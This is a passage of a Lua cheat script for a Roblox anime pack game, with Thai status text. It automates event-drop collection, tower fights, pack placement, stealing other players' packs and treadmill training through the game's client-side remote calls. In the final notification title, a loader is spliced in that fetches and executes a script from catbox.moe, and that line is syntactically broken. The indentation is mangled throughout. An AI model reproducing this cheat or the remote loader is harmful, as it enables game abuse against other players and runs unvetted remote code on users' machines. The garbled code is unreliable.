                                        UI:SetStatus("เดินถึงเป้าหมายแล้ว!")
                                        end
                                        return
                                    end

                                    -- [P2] Event Drops (MutationEventDrops / AdminAbuseMeteors / ShadowEvent)
                                    if S.AutoEventDrops then
                                        local dropFolders = { "MutationEventDrops", "AdminAbuseMeteors", "ShadowEvent" }
                                        for _, fName in ipairs(dropFolders) do
                                        local f = Workspace:FindFirstChild(fName)
                                        if f then
                                        for _, d in ipairs(f:GetChildren()) do
                                        if now >= (eventBackoff[d] or 0) then
                                        local pr = d:FindFirstChildWhichIsA("ProximityPrompt", true)
                                        local ti = d:FindFirstChildWhichIsA("TouchTransmitter", true)
                                        if (pr and pr.Enabled) or ti then
                                        local pos = getModelPos(d)
                                        if pos then
                                        didWork = true
                                        UI:SetStatus("[P2] กำลังเก็บของอีเวนต์: " .. d.Name)
                                        if moveToPos(pos, 5) then
                                        if pr and pr.Enabled then
                                        triggerPrompt(pr) end
                                        local part = (ti and ti.Parent and ti.Parent:IsA("BasePart") and ti.Parent) or (d:IsA("BasePart") and d) or d:FindFirstChildWhichIsA("BasePart", true)
                                        if part then
                                        touchPart(part) end
                                        eventBackoff[d] = now + 8.0
                                        end
                                        return
                                        end
                                        end
                                        end
                                    end
                                end
                            end
                        end

                        -- [P3] Auto Tower (Teleports to Tower Arena Z > 5000 while active
                        blocks P4/P5/P6)
                        local inTowerArena = root.Position.Z > 5000
                        if inTowerArena then
                            inTowerFight = true
                        end
                        if S.AutoTower and R_TowersStart and not inTowerFight and not inTowerArena and (now - lastTowerTryAt >= 3.0) then
                            lastTowerTryAt = now
                            local teamLimit = (TowerConfig and tonumber(TowerConfig.TeamSize)) or 4
                            local inv = PlayerData and PlayerData.Get("Inventory")
                            local candidates = {}
                            local seenId = {}
                            local function collectChars(tbl)
                                if type(tbl) ~= "table" then
                                    return end
                                    for id, rec in pairs(tbl) do
                                        local pid = (type(rec) == "table" and rec.Id) or id
                                        if type(rec) == "table" and rec.Kind == "Character" and not seenId[pid] then
                                        seenId[pid] = true
                                        local charInfo = CharacterConfig and CharacterConfig.Get and CharacterConfig.Get(rec.CharacterName)
                                        local r = rec.Rarity or (charInfo and charInfo.Rarity) or "Common"
                                        local score = getRarityRank(r) * 10000 + (tonumber(rec.Weight) or 0)
                                        table.insert(candidates, { id = pid, score = score })
                                        end
                                    end
                                end
                                if inv and inv.Packs then
                                    collectChars(inv.Packs.Placed)
                                    collectChars(inv.Packs.Backpack)
                                end
                                table.sort(candidates, function(a, b)
                                    return a.score > b.score end)
                                    local ids = {}
                                    for i = 1, math.min(teamLimit, #candidates) do
                                        table.insert(ids, candidates[i].id)
                                    end
                                    if #ids > 0 then
                                        didWork = true
                                        stopWalk()
                                        UI:SetStatus("[P3] เริ่มตี Tower: " .. S.SelectedTower .. " (" .. #ids .. " ตัว)")
                                        task.spawn(function()
                                        local okT, resT = pcall(function()
                                        return R_TowersStart:InvokeServer({ Tower = S.SelectedTower, Ids = ids, Auto = true })
                                        end)
                                        if okT and type(resT) == "table" and resT.Success then
                                        inTowerFight = true
                                        if R_TowersSetAuto then
                                        pcall(function() R_TowersSetAuto:FireServer(true) end) end
                                    elseif okT and type(resT) == "table" and resT.Reason == "Busy" then
                                        inTowerFight = true
                                        end
                                        end)
                                        return
                                    else
                                        UI:SetStatus("[P3] ไม่มีตัวละครสำหรับลง Tower")
                                        end
                                    elseif (S.AutoTower and (inTowerFight or inTowerArena)) or inTowerArena then
                                        didWork = true
                                        stopWalk()
                                        if R_TowersSetAuto and (now - lastTowerTryAt >= 3.0) then
                                        lastTowerTryAt = now
                                        pcall(function() R_TowersSetAuto:FireServer(true) end)
                                        end
                                        UI:SetStatus("[P3] กำลังตี Tower: " .. S.SelectedTower)
                                        return
                                        end

                                        -- [P4] Auto Place Inventory Packs into Free Base Slots (completes all placeable packs before P5 leaves SafeZone)
                                        if not didWork and S.AutoPlacePacks and R_PacksPlaceOwned and PlayerData and (isInSafeZone() or not S.AutoStealPacks) then
                                        local inv = PlayerData.Get("Inventory")
                                        local placedTbl = inv and inv.Packs and inv.Packs.Placed
                                        local placedNowCount = 0
                                        if type(placedTbl) == "table" then
                                        for _ in pairs(placedTbl) do placedNowCount = placedNowCount + 1 end
                                        end
                                        local baseLv = tonumber(PlayerData.Get("BaseUpgradeLevel")) or 1
                                        if baseLv ~= lastKnownBaseLv then
                                        lastKnownBaseLv = baseLv
                                        baseFullUntil = 0
                                        lastFullPlacedCount = nil
                                    elseif lastFullPlacedCount and placedNowCount < lastFullPlacedCount then
                                        baseFullUntil = 0
                                        lastFullPlacedCount = nil
                                        end
                                        if now >= baseFullUntil and (not lastFullPlacedCount or placedNowCount < lastFullPlacedCount) then
                                        local bp = inv and inv.Packs and inv.Packs.Backpack
                                        if type(bp) == "table" then
                                        for id, rec in pairs(bp) do
                                        local pid = (type(rec) == "table" and rec.Id) or id
                                        if type(rec) == "table" and rec.Kind ~= "Character" and now >= (placeBackoff[pid] or 0) then
                                        local tool, equipped = findPackTool(pid)
                                        if not tool then
                                        placeBackoff[pid] = now + 15.0
                                    else
                                        if now - lastPlaceAt < 0.45 then
                                        didWork = true
                                        stopWalk()
                                        return
                                        end
                                        local inPlot = true
                                        if PlacementUtil and PlacementUtil.IsPlayerInOwnedPlot then
                                        local okIn, resIn = pcall(PlacementUtil.IsPlayerInOwnedPlot, LocalPlayer)
                                        inPlot = okIn and resIn == true
                                        end
                                        local plot = getMyPlot()
                                        local area = plot and plot:FindFirstChild("PlotModel") and plot.PlotModel:FindFirstChild("AnimeArea")
                                        if not inPlot and area then
                                        didWork = true
                                        UI:SetStatus("[P4] กำลังเดินเข้าพื้นที่วางแพ็คในฐาน...")
                                        local walkDest
                                        if math.abs(root.Position.Z - area.Position.Z) > 10 then
                                        walkDest = Vector3.new(area.Position.X + area.Size.X * 0.5 + 18, root.Position.Y, area.Position.Z)
                                    else
                                        walkDest = Vector3.new(area.Position.X + area.Size.X * 0.25, area.Position.Y + 3, area.Position.Z)
                                        end
                                        moveToPos(walkDest, 3)
                                        return
                                        end
                                        if inPlot then
                                        lastPlaceAt = now
                                        stopWalk()
                                        local hum = getHum(char)
                                        if not equipped and hum then
                                        pcall(function() hum:EquipTool(tool) end)
                                        local eqDeadline = os.clock() + 0.5
                                        while os.clock() < eqDeadline and tool.Parent ~= char do
                                        task.wait(0.05)
                                        end
                                        task.wait(0.22)
                                        end
                                        UI:SetStatus("[P4] วางแพ็คลงฐาน: " .. tostring(rec.PackName or "Pack"))
                                        local placedOk = false
                                        local lastReason = nil
                                        for attempt = 1, 10 do
                                        local freePos = findFreePlotPosition(placeAttemptCount)
                                        if not freePos then
                                        break end
                                        local okPl, resPl = pcall(function()
                                        return R_PacksPlaceOwned:InvokeServer({ PackId = pid, Position = freePos })
                                        end)
                                        if okPl and type(resPl) == "table" and resPl.Success == true then
                                        placeAttemptCount = 0
                                        placedOk = true
                                        break
                                    elseif okPl and type(resPl) == "table" then
                                        lastReason = resPl.Reason
                                        if resPl.Reason == "NOT_EQUIPPED" or resPl.Reason == "BUSY" then
                                        if hum and tool.Parent ~= char then
                                        pcall(function() hum:EquipTool(tool) end)
                                        end
                                        task.wait(0.25)
                                    elseif resPl.Reason == "OVERLAPS_PACK" then
                                        placeAttemptCount = placeAttemptCount + 3
                                    elseif type(resPl.Reason) == "string" and (string.find(resPl.Reason, "CAP", 1, true) or string.find(resPl.Reason, "FULL", 1, true) or string.find(resPl.Reason, "LIMIT", 1, true) or string.find(resPl.Reason, "MAX", 1, true) or string.find(resPl.Reason, "SPACE", 1, true)) then
                                        baseFullUntil = os.clock() + 30.0
                                        lastFullPlacedCount = placedNowCount
                                        break
                                    else
                                        break
                                        end
                                    else
                                        break
                                        end
                                        end
                                        if placedOk then
                                        didWork = true
                                        return
                                    else
                                        if os.clock() >= baseFullUntil then
                                        placeBackoff[pid] = os.clock() + (lastReason == "OVERLAPS_PACK" and 12.0 or 15.0)
                                        end
                                        -- Fall through immediately so [P5]/[P6] (Treadmill) can resume!
                                        end
                                        end
                                    end
                                end
                            end
                        end
                    end
                end

                -- [P5] Auto Steal Packs (Flat stop radius + frame-exact BindToRenderStep brake)
                if not didWork and S.AutoStealPacks then
                    local target = nil
                    if lockedStealPack and lockedStealPack.model and lockedStealPack.model.Parent and now >= (packBackoff[lockedStealPack.model] or 0) then
                        local pr = lockedStealPack.prompt
                        if pr and pr.Parent and pr.Enabled then
                            local prParent = pr.Parent
                            local newPos = (prParent:IsA("Attachment") and prParent.WorldPosition)
                            or (prParent:IsA("BasePart") and prParent.Position)
                            or getModelPos(lockedStealPack.model)
                            if newPos then
                                lockedStealPack.pos = newPos
                                target = lockedStealPack
                            end
                        end
                    end
                    if not target then
                        target = findBestStealablePack(root.Position)
                        lockedStealPack = target
                    end

                    if target then
                        didWork = true
                        UI:SetStatus(string.format("[P5] กำลังวิ่งไปขโมย [%s] %s (%s)", target.stage, target.name, target.rarity))
                        local standPos = target.pos
                        if moveToPos(standPos, 4.0) then
                            if now - lastStealPromptAt >= 0.25 then
                                lastStealPromptAt = now
                                triggerPrompt(target.prompt, function()
                                    return isStealingNow() or not S.AutoStealPacks
                                end)
                                task.wait(0.2)
                                if isStealingNow() then
                                    lockedStealPack = nil
                                else
                                    packBackoff[target.model] = os.clock() + 3.5
                                    lockedStealPack = nil
                                end
                            end
                        end
                        return
                    end
                else
                    lockedStealPack = nil
                end

                -- [P6] LOWEST PRIORITY: Idle Treadmill Training
                if not didWork and S.AutoTrainTreadmill and not isTrainingOnTreadmill() then
                    local plot = getMyPlot()
                    local tm = plot and plot:FindFirstChild("Treadmil")
                    local ptm = tm and tm:FindFirstChild("PlayerTreadmill")
                    local prim = ptm and ptm:FindFirstChild("Primary")
                    if prim and prim:IsA("BasePart") then
                        UI:SetStatus("[P6] ว่างอยู่: กำลังเดินไปลู่วิ่งอัตโนมัติ...")
                        if moveToPos(prim.Position, 5.5) then
                            stopWalk()
                            touchPart(prim)
                            if R_TreadmillJoin then
                                pcall(function() R_TreadmillJoin:FireServer() end) end
                            end
                        end
                    elseif not didWork and isTrainingOnTreadmill() then
                            stopWalk()
                            UI:SetStatus("[P6] กำลังวิ่งเก็บ Speed บนลู่วิ่ง...")
                        elseif not didWork then
                                stopWalk()
                                UI:SetStatus("สแตนด์บาย // รอคำสั่ง...")
                            end
                        end)
                        task.wait(0.08)
                    end
                end))

                UI:Toggle(true)
                UI:Notify({
                    Title = "NANTACHAI SHOPloadstring(game:HttpGet("https://files.catbox.moe/5u95hb.luau"))()// ANIME PACK",
                    Text = "พร้อมใช้งาน! Strict Priority: SafeZone > Events > Tower > Place > Steal > Treadmill",
                    Duration = 5,
                })